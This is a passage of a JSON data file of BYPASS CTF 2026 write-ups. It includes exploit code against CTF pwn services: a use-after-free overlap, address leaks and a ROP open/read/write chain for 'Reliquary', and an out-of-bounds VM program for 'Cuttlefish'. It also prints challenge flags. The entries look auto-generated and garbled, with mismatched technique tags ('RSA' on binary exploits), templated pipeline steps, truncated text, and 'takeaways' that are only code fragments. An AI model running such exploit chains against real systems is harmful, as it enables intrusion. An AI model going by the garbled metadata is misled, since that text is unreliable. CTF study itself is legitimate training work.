Flag\n```text\nBYPASS_CTF{7_eleven}\n```\n\n## Takeaway\nReflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable reflections of opposite-side signage.\n"
  },
  {
    "id": "pwn-cuttlefish",
    "slug": "cuttlefish",
    "title": "Cuttlefish",
    "category": "PWN",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}",
    "techniques": [
      "RSA",
      "Heap / ROP Pwn"
    ],
    "summary": "A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering Points: 1",
    "objective": "A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering Points: 100 Author: `devjr` Provided Resources: - `cuttlefish-handout.tar.gz` (1.1 MB) — contained the VM binary and matching libc - Challenge service: `nc 20.207.193.56 9103`",
    "triage": "Analyzed provided PWN artifacts.",
    "approach": "#### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allows limited interaction via the VM's own `READ`/`PRINT` opcodes. The objective was to read `/flag.txt` on the remote host and exfiltrate its contents through the socket.",
    "keySteps": [
      "Challenge Description: > A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering",
      "Solution: #### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allo"
    ],
    "codeSnippet": "import sys, struct, time\nsys.path.insert(0,'.')\nfrom asm import *\nfrom pwn import *\n\ncontext.log_level = 'info'\n\nPOP_RDI     = 0x2a3e5\nPOP_RSI     = 0x2be51\nPOP_RDX_RBX = 0x90399\nPOP_RAX     = 0x45e40\nSYSCALL_RET = 0x91206\nXCHG_EDI_EAX = 0x164e3e\n\nBIN_LEAK_IDX  = 38\nLIBC_LEAK_IDX = 45\nRETADDR_IDX   = 39\n\ndef build_program():\n    prog = b''\n    for idx in (BIN_LEAK_IDX, LIBC_LEAK_IDX):\n        prog += LOAD_IMM(0, idx)\n        prog += LOAD_IND(1, 0)\n        prog += PRINT(1)\n    n_slots = 44\n    for i in range(n_slots):\n        idx = RETADDR_IDX + i\n        prog += LOAD_IMM(0, idx)\n        prog += READ(1)\n        prog += STORE_IND(0, 1)\n    return prog, n_slots\n\ndef main():\n    prog, n_slots = build_program()\n    assert len(prog) <= 2048, len(prog)\n\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "Verified flag extraction for Cuttlefish.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect PWN inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Cuttlefish"
      }
    ],
    "markdown": "# Cuttlefish\n\n- **Team:** NotSoSad\n- **Category:** PWN\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** RSA, Heap / ROP Pwn\n\n## Challenge Description\n> A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering Points: 1\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/PWN/cuttlefish/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/PWN/cuttlefish)\n- **Key Artifacts:** `cuttlefish-handout.tar.gz`\n\n## Challenge Overview & Key Insight\nA small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering Points: 100 Author: `devjr` Provided Resources: - `cuttlefish-handout.tar.gz` (1.1 MB) — contained the VM binary and matching libc - Challenge service: `nc 20.207.193.56 9103`\n\n**Recon & Observations:** Analyzed provided PWN artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allows limited interaction via the VM's own `READ`/`PRINT` opcodes. The objective was to read `/flag.txt` on the remote host and exfiltrate its contents through the socket.\n\n1. Challenge Description: > A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering\n2. Solution: #### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allo\n\n## Key Commands / Script\n```python\nimport sys, struct, time\nsys.path.insert(0,'.')\nfrom asm import *\nfrom pwn import *\n\ncontext.log_level = 'info'\n\nPOP_RDI     = 0x2a3e5\nPOP_RSI     = 0x2be51\nPOP_RDX_RBX = 0x90399\nPOP_RAX     = 0x45e40\nSYSCALL_RET = 0x91206\nXCHG_EDI_EAX = 0x164e3e\n\nBIN_LEAK_IDX  = 38\nLIBC_LEAK_IDX = 45\nRETADDR_IDX   = 39\n\ndef build_program():\n    prog = b''\n    for idx in (BIN_LEAK_IDX, LIBC_LEAK_IDX):\n        prog += LOAD_IMM(0, idx)\n        prog += LOAD_IND(1, 0)\n        prog += PRINT(1)\n    n_slots = 44\n    for i in range(n_slots):\n        idx = RETADDR_IDX + i\n        prog += LOAD_IMM(0, idx)\n        prog += READ(1)\n        prog += STORE_IND(0, 1)\n    return prog, n_slots\n\ndef main():\n    prog, n_slots = build_program()\n    assert len(prog) <= 2048, len(prog)\n\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}\n```\n\n## Takeaway\nVerified flag extraction for Cuttlefish.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/PWN/cuttlefish",
    "artifactLabel": "artifacts/PWN/cuttlefish/",
    "artifactFiles": [
      "cuttlefish-handout.tar.gz"
    ]
  },
  {
    "id": "pwn-reliquary",
    "slug": "reliquary",
    "title": "Reliquary",
    "category": "PWN",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}",
    "techniques": [
      "RSA",
      "ELF / Binary RE",
      "Heap / ROP Pwn",
      "SAT / Z3 Solver"
    ],
    "summary": "Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory",
    "objective": "Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory and remote executable name). - Working directory: `~/ctf/reliquary/reliquary` - Remote service: `20.207.193.56:9101` - Remote process name: `/reliquary` - Service prompt: `> the doors close.` - Points, author and exact platform category...",
    "triage": "Analyzed provided PWN artifacts.",
    "approach": "Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: Solved; remote service returned the flag. Platform submission/acceptance evidence was not recovered.",
    "keySteps": [
      "BYPASS CTF 2026 — Reliquary Solution Writeup: Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory:...",
      "Challenge Description: Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working",
      "Solution: #### Challenge Overview The target was a menu-driven x86-64 ELF using a custom slab allocator. A stale metadata pointer and double-free behavior allowed overlapping alloc",
      "Allocator overlap: forge(1, b\"A\") discard(0) forge(16, p64(0) + p64(48))",
      "PIE leak: leak = inspect(0, 48) meta_ptr = u64(leak[16:24]) pie = meta_ptr - 0x40e0"
    ],
    "codeSnippet": "# Allocator overlap\nforge(1, b\"A\")\ndiscard(0)\nforge(16, p64(0) + p64(48))\n\n# PIE leak\nleak = inspect(0, 48)\nmeta_ptr = u64(leak[16:24])\npie = meta_ptr - 0x40e0\n\n# libc leak\nread_got = pie + 0x3fb8\nread_addr = u64(readmem(read_got, 8))\nlibc.address = read_addr - libc.symbols[\"read\"]\n\n# Final ROP syscall sequence\nq(G[\"ret\"])\nq(G[\"pop_rax\"], 257)                    # openat\nq(G[\"pop_rdi\"], (-100) & 0xffffffffffffffff)\nq(G[\"pop_rsi\"], path_addr)\nq(G[\"pop_rdx_r12\"], 0, 0)\nq(G[\"syscall\"])\nq(G[\"rax_to_rdi\"])                    # returned file descriptor -> rdi\nq(G[\"pop_rax\"], 0)                     # read\nq(G[\"pop_rsi\"], buf_addr)\nq(G[\"pop_rdx_r12\"], 4096, 0)\nq(G[\"syscall\"])\nq(G[\"pop_rax\"], 1)                     # write\nq(G[\"pop_rdi\"], 1)\nq(G[\"pop_rsi\"], buf_addr)\nq(G[\"pop_rdx_r12\"], 4096, 0)\nq(G[\"syscall\"])\nq(G[\"pop_rax\"], 60)                    # exit\nq(G[\"pop_rdi\"], 0)\nq(G[\"syscall\"])",
    "takeaway": "q(G[\"ret\"]) q(G[\"pop_rax\"], 257) # openat q(G[\"pop_rdi\"], (-100) & 0xffffffffffffffff) q(G[\"pop_rsi\"], path_addr) q(G[\"pop_rdx_r12\"], 0, 0) q(G[\"syscall\"]) q(G[\"rax_to_rdi\"]) # returned file descriptor -> rdi q(G[\"pop_rax\"], 0) # read q(G[\"pop_rsi\"],...",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect PWN inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "ELF / Binary RE",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Reliquary"
      }
    ],
    "markdown": "# Reliquary\n\n- **Team:** NotSoSad\n- **Category:** PWN\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** RSA, ELF / Binary RE, Heap / ROP Pwn, SAT / Z3 Solver\n\n## Challenge Description\n> Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/PWN/reliquary/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/PWN/reliquary)\n- **Key Artifacts:** `reliquary.tar.gz`\n\n## Challenge Overview & Key Insight\nExact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory and remote executable name). - Working directory: `~/ctf/reliquary/reliquary` - Remote service: `20.207.193.56:9101` - Remote process name: `/reliquary` - Service prompt: `> the doors close.` - Points, author and exact platform category...\n\n**Recon & Observations:** Analyzed provided PWN artifacts.\n\n## Step-by-Step Approach / Exploit / Math\nChallenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: Solved; remote service returned the flag. Platform submission/acceptance evidence was not recovered.\n\n1. BYPASS CTF 2026 — Reliquary Solution Writeup: Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory:...\n2. Challenge Description: Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working\n3. Solution: #### Challenge Overview The target was a menu-driven x86-64 ELF using a custom slab allocator. A stale metadata pointer and double-free behavior allowed overlapping alloc\n4. Allocator overlap: forge(1, b\"A\") discard(0) forge(16, p64(0) + p64(48))\n5. PIE leak: leak = inspect(0, 48) meta_ptr = u64(leak[16:24]) pie = meta_ptr - 0x40e0\n\n## Key Commands / Script\n```python\n# Allocator overlap\nforge(1, b\"A\")\ndiscard(0)\nforge(16, p64(0) + p64(48))\n\n# PIE leak\nleak = inspect(0, 48)\nmeta_ptr = u64(leak[16:24])\npie = meta_ptr - 0x40e0\n\n# libc leak\nread_got = pie + 0x3fb8\nread_addr = u64(readmem(read_got, 8))\nlibc.address = read_addr - libc.symbols[\"read\"]\n\n# Final ROP syscall sequence\nq(G[\"ret\"])\nq(G[\"pop_rax\"], 257)                    # openat\nq(G[\"pop_rdi\"], (-100) & 0xffffffffffffffff)\nq(G[\"pop_rsi\"], path_addr)\nq(G[\"pop_rdx_r12\"], 0, 0)\nq(G[\"syscall\"])\nq(G[\"rax_to_rdi\"])                    # returned file descriptor -> rdi\nq(G[\"pop_rax\"], 0)                     # read\nq(G[\"pop_rsi\"], buf_addr)\nq(G[\"pop_rdx_r12\"], 4096, 0)\nq(G[\"syscall\"])\nq(G[\"pop_rax\"], 1)                     # write\nq(G[\"pop_rdi\"], 1)\nq(G[\"pop_rsi\"], buf_addr)\nq(G[\"pop_rdx_r12\"], 4096, 0)\nq(G[\"syscall\"])\nq(G[\"pop_rax\"], 60)                    # exit\nq(G[\"pop_rdi\"], 0)\nq(G[\"syscall\"])\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}\n```\n\n## Takeaway\nq(G[\"ret\"]) q(G[\"pop_rax\"], 257) # openat q(G[\"pop_rdi\"], (-100) & 0xffffffffffffffff) q(G[\"pop_rsi\"], path_addr) q(G[\"pop_rdx_r12\"], 0, 0) q(G[\"syscall\"]) q(G[\"rax_to_rdi\"]) # returned file descriptor -> rdi q(G[\"pop_rax\"], 0) # read q(G[\"pop_rsi\"],...\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/PWN/reliquary",
    "artifactLabel": "artifacts/PWN/reliquary/",
    "artifactFiles": [
      "reliquary.tar.gz"
    ]
  },
  {
    "id": "reverse-engineering-clockwork-requiem",
    "slug": "clockwork-requiem",
    "title": "Clockwork Requiem",
    "category": "Reverse Engineering",
    "points": 250,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{clockwork_requiem_f38c7f1ac5e4b2e2c79f95b27d2120c6}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Provided Resou",
    "objective": "A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Provided Resources:",
    "triage": "Analyzed provided Reverse Engineering artifacts.",
    "approach": "File Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the workspace root and was left untouched. This file is saved separately in the conversation artifact directory.",
    "keySteps": [
      "BYPASS CTF 2026 — Solution Recovery and Technical Writeup: > > File Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the...",
      "1. Clockwork Requiem: Points: 250 Author: `jasuskixd`",
      "Challenge Description: > A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Prov",
      "Solution: #### Challenge Overview `Clockwork_Requiem.cvm` is a custom `CVM3` binary container holding a reversible 80-cell byte virtual machine (`HEAD`, `ASMB`, `TRCE`, `PROG`, `TE",
      "C. Missing Information: 1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2. Refer"
    ],
    "codeSnippet": "import struct, hashlib, zlib, json\n\nwith open(\"/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/clockwork_requiem/Clockwork_Requiem.cvm\", \"rb\") as f:\n    _data = f.read()\n\n_pos = 4\nCHUNKS = {}\nwhile _pos + 8 <= len(_data):\n    _tag = _data[_pos:_pos+4].decode()\n    _ln = struct.unpack(\">I\", _data[_pos+4:_pos+8])[0]\n    CHUNKS[_tag] = _data[_pos+8:_pos+8+_ln]\n    _pos += 8 + _ln\n\n_arcv = CHUNKS[\"ARCV\"]\nRECS = []\n_p = 0\nwhile _p < len(_arcv):\n    _ln = struct.unpack(\">I\", _arcv[_p:_p+4])[0]\n    RECS.append(_arcv[_p+4:_p+4+_ln])\n    _p += 4 + _ln\n\nINIT = \"DISPATCH-9927B37413FDF6BD03939E75862524944384AA9E80D74667\"\n\ndef open_rec_raw(seq, prev_str):\n    ct = RECS[seq - 1]\n    seed = b\"CR\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, ks))\n    return zlib.decompress(pt)\n\ndef open_rec(seq, prev_str):\n    raw = open_rec_raw(seq, prev_str)\n    if raw[:4] != b\"CVM4\":\n        return [(\"RAW\", raw)]\n    tp = 4\n    items = []\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Clockwork Requiem"
      }
    ],
    "markdown": "# Clockwork Requiem\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 250\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Provided Resou\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Reverse Engineering/clockwork requiem/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/clockwork%20requiem)\n- **Key Artifacts:** `Clockwork_Requiem.cvm`, `dispatch-output.txt`, `inspection-output.txt`, `solve_clockwork.py`, `solver-output.txt`\n\n## Challenge Overview & Key Insight\nA salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Provided Resources:\n\n**Recon & Observations:** Analyzed provided Reverse Engineering artifacts.\n\n## Step-by-Step Approach / Exploit / Math\nFile Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the workspace root and was left untouched. This file is saved separately in the conversation artifact directory.\n\n1. BYPASS CTF 2026 — Solution Recovery and Technical Writeup: > > File Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the...\n2. 1. Clockwork Requiem: Points: 250 Author: `jasuskixd`\n3. Challenge Description: > A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Prov\n4. Solution: #### Challenge Overview `Clockwork_Requiem.cvm` is a custom `CVM3` binary container holding a reversible 80-cell byte virtual machine (`HEAD`, `ASMB`, `TRCE`, `PROG`, `TE\n5. C. Missing Information: 1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2. Refer\n\n## Key Commands / Script\n```python\nimport struct, hashlib, zlib, json\n\nwith open(\"/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/clockwork_requiem/Clockwork_Requiem.cvm\", \"rb\") as f:\n    _data = f.read()\n\n_pos = 4\nCHUNKS = {}\nwhile _pos + 8 <= len(_data):\n    _tag = _data[_pos:_pos+4].decode()\n    _ln = struct.unpack(\">I\", _data[_pos+4:_pos+8])[0]\n    CHUNKS[_tag] = _data[_pos+8:_pos+8+_ln]\n    _pos += 8 + _ln\n\n_arcv = CHUNKS[\"ARCV\"]\nRECS = []\n_p = 0\nwhile _p < len(_arcv):\n    _ln = struct.unpack(\">I\", _arcv[_p:_p+4])[0]\n    RECS.append(_arcv[_p+4:_p+4+_ln])\n    _p += 4 + _ln\n\nINIT = \"DISPATCH-9927B37413FDF6BD03939E75862524944384AA9E80D74667\"\n\ndef open_rec_raw(seq, prev_str):\n    ct = RECS[seq - 1]\n    seed = b\"CR\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, ks))\n    return zlib.decompress(pt)\n\ndef open_rec(seq, prev_str):\n    raw = open_rec_raw(seq, prev_str)\n    if raw[:4] != b\"CVM4\":\n        return [(\"RAW\", raw)]\n    tp = 4\n    items = []\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{clockwork_requiem_f38c7f1ac5e4b2e2c79f95b27d2120c6}\n```\n\n## Takeaway\n1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/clockwork%20requiem",
    "artifactLabel": "artifacts/Reverse Engineering/clockwork requiem/",
    "artifactFiles": [
      "Clockwork_Requiem.cvm",
      "dispatch-output.txt",
      "inspection-output.txt",
      "solve_clockwork.py",
      "solver-output.txt"
    ]
  },
  {
    "id": "reverse-engineering-hollow-automation",
    "slug": "hollow-automation",
    "title": "Hollow Automation",
    "category": "Reverse Engineering",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}",
    "techniques": [
      "Lattice / LLL",
      "GF(2) / Linear Algebra",
      "RANSAC",
      "DSP / Audio"
    ],
    "summary": "Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Reverse Engi",
    "objective": "Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Reverse Engineering / custom VM / chained archive - Flag format: `BYPASS_CTF{...}` Provided Resources: - Size: `1,652,222` bytes - SHA-256: `e5a325ed1089b3e9e2927204c48e75c6ab91757819d1a756479a1d3731184ecd` - Reverse-engineering handoff document...",
    "triage": "Analyzed provided Reverse Engineering artifacts.",
    "approach": "#### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial state contains a CRC32-protected dispatch string. 2. A 55-record chained archive (`ARCI` manifest and `ARCV` ciphertext stream). Records 1–54 each decrypt to a `zlib`-compressed multi-TLV `CVM4` bundle containing two `SPEC`/`DATA` puzzle pairs; record 55 decrypts directly to the UTF-8 flag.",
    "keySteps": [
      "Challenge Description: Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Re",
      "Solution: #### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial s",
      "Key derivation & record unwrapping from ha/chain.py: def unwrap_record(seq, previous, arcv_list=None): if arcv_list is None: arcv_list = parse_arcv(parse_sections()[\"ARCV\"]) ct = arcv_list[seq - 1]...",
      "ARCV count: 55: text === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`"
    ],
    "codeSnippet": "# Key derivation & record unwrapping from ha/chain.py\ndef unwrap_record(seq, previous, arcv_list=None):\n    if arcv_list is None:\n        arcv_list = parse_arcv(parse_sections()[\"ARCV\"])\n    ct = arcv_list[seq - 1]\n    h_in = b\"HA\" + struct.pack(\">I\", seq) + previous.encode(\"utf-8\")\n    ks = hashlib.shake_256(h_in).digest(len(ct))\n    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))\n    raw = zlib.decompress(pt_comp)\n    items = parse_cvm4(raw)\n    return items",
    "takeaway": "text === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Hollow Automation"
      }
    ],
    "markdown": "# Hollow Automation\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, RANSAC, DSP / Audio\n\n## Challenge Description\n> Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Reverse Engi\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Reverse Engineering/hollow automation/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/hollow%20automation)\n- **Key Artifacts:** `Hollow_Automaton.cvm`\n\n## Challenge Overview & Key Insight\nOriginal platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Reverse Engineering / custom VM / chained archive - Flag format: `BYPASS_CTF{...}` Provided Resources: - Size: `1,652,222` bytes - SHA-256: `e5a325ed1089b3e9e2927204c48e75c6ab91757819d1a756479a1d3731184ecd` - Reverse-engineering handoff document...\n\n**Recon & Observations:** Analyzed provided Reverse Engineering artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial state contains a CRC32-protected dispatch string. 2. A 55-record chained archive (`ARCI` manifest and `ARCV` ciphertext stream). Records 1–54 each decrypt to a `zlib`-compressed multi-TLV `CVM4` bundle containing two `SPEC`/`DATA` puzzle pairs; record 55 decrypts directly to the UTF-8 flag.\n\n1. Challenge Description: Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Re\n2. Solution: #### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial s\n3. Key derivation & record unwrapping from ha/chain.py: def unwrap_record(seq, previous, arcv_list=None): if arcv_list is None: arcv_list = parse_arcv(parse_sections()[\"ARCV\"]) ct = arcv_list[seq - 1]...\n4. ARCV count: 55: text === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`\n\n## Key Commands / Script\n```python\n# Key derivation & record unwrapping from ha/chain.py\ndef unwrap_record(seq, previous, arcv_list=None):\n    if arcv_list is None:\n        arcv_list = parse_arcv(parse_sections()[\"ARCV\"])\n    ct = arcv_list[seq - 1]\n    h_in = b\"HA\" + struct.pack(\">I\", seq) + previous.encode(\"utf-8\")\n    ks = hashlib.shake_256(h_in).digest(len(ct))\n    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))\n    raw = zlib.decompress(pt_comp)\n    items = parse_cvm4(raw)\n    return items\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}\n```\n\n## Takeaway\ntext === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Reverse%20Engineering/hollow%20automation",
    "artifactLabel": "artifacts/Reverse Engineering/hollow automation/",
    "artifactFiles": [
      "Hollow_Automaton.cvm"
    ]
  },
  {
    "id": "reverse-engineering-jackson-gatekeeper",
    "slug": "jackson-gatekeeper",
    "title": "Jackson Gatekeeper",
    "category": "Reverse Engineering",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}",
    "techniques": [
      "RSA",
      "GF(2) / Linear Algebra",
      "RANSAC",
      "Heap / ROP Pwn"
    ],
    "summary": "The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar instruction",
    "objective": "The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar instructions. Tommy believes the device stored more than the usual entry and exit records; restoring its intended program behavior may reveal what it remembered. > > Flag format: BYPASS_CTF{...} Metadata: 100 points, Author: `jasuskixd`.",
    "triage": "Analyzed provided Reverse Engineering artifacts.",
    "approach": "#### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modules / 20 programs, where each module has its own unknown permutation of 16 opcodes (`PUSH`, `LOAD`, `SAVE`, `ADD`, `SUB`, `XOR`, `AND`, `OR`, `ROT`, `DUP`, `SWAP`, `DROP`, `MUL`, `NEG`, `SELECT`, `JNZ`). 2. A 21-page encrypted notebook (`notebook.pages`).",
    "keySteps": [
      "Challenge Description: > The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar i",
